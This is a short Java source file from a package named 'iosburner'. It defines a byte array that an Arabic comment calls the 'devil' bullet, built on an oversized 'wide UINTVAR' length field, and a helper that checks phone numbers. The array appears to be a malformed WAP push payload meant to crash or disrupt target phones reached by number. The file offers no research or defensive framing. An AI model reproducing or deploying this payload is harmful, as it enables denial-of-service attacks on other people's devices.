package com.eni.iosburner;

public final class Payloads {
    private Payloads() {}

    // الرصاصة "الشيطانية" التي تعتمد على الطول الواسع (Wide UINTVAR)
    public static final byte[] PAYLOAD_DEVIL_WIDE = new byte[]{
            0x01, 0x06, (byte) 0x88,
            (byte) 0xFF, (byte) 0xFF, (byte) 0xFF, (byte) 0xFF, 0x7F,
            0x00
    };

    public static boolean isValidNumber(String raw) {
        if (raw == null) return false;
        String s = raw.trim();
        if (s.isEmpty()) return false;
        if (s.startsWith("+")) s = s.substring(1);
        else if (s.startsWith("00")) s = s.substring(2);
        s = s.replaceAll("[^0-9]", "");
        return s.length() >= 7 && s.length() <= 15;
    }
}
